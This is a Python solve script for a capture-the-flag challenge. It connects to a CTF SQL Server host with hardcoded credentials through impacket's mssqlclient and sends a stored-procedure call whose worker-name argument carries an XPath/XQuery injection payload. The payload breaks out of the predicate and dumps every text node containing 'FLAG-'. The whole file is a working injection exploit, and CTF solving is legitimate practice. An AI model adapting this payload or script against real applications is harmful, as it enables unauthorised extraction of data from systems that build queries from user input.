#!/usr/bin/env python3
import os
import re
import subprocess
import tempfile
from pathlib import Path

HOST = "challenges.ringzer0ctf.com"
PORT = "10376"
USER = "worker"
PASSWORD = "NorthSec2023!"
HERE = Path(__file__).resolve().parent

PAYLOAD = 'x"]/child::node(), <hits>{ for $t in //text()[contains(., "FLAG-")] return <t>{string($t)}</t> }</hits>, //worker[@name="x'


def main():
    sql = f"SET NOCOUNT ON;\nUSE god;\nEXEC [dbo].[GetWorkerProperty] @workername = '{PAYLOAD}';\n"
    with tempfile.NamedTemporaryFile("w", suffix=".sql", delete=False) as f:
        f.write(sql)
        path = f.name
    env = os.environ.copy()
    env["PYTHONPATH"] = str(HERE / "pydeps") + os.pathsep + env.get("PYTHONPATH", "")
    cmd = [
        "python3",
        str(HERE / "pydeps" / "bin" / "mssqlclient.py"),
        f"{USER}:{PASSWORD}@{HOST}",
        "-port",
        PORT,
        "-file",
        path,
    ]
    try:
        cp = subprocess.run(cmd, text=True, capture_output=True, timeout=30, env=env)
    finally:
        os.unlink(path)
    combined = cp.stdout + "\n" + cp.stderr
    flags = sorted(set(re.findall(r"FLAG-[0-9a-fA-F]{32}", combined)))
    if not flags:
        print(combined[-2000:])
        raise SystemExit("no flag recovered")
    for flag in flags:
        print(flag)


if __name__ == "__main__":
    main()
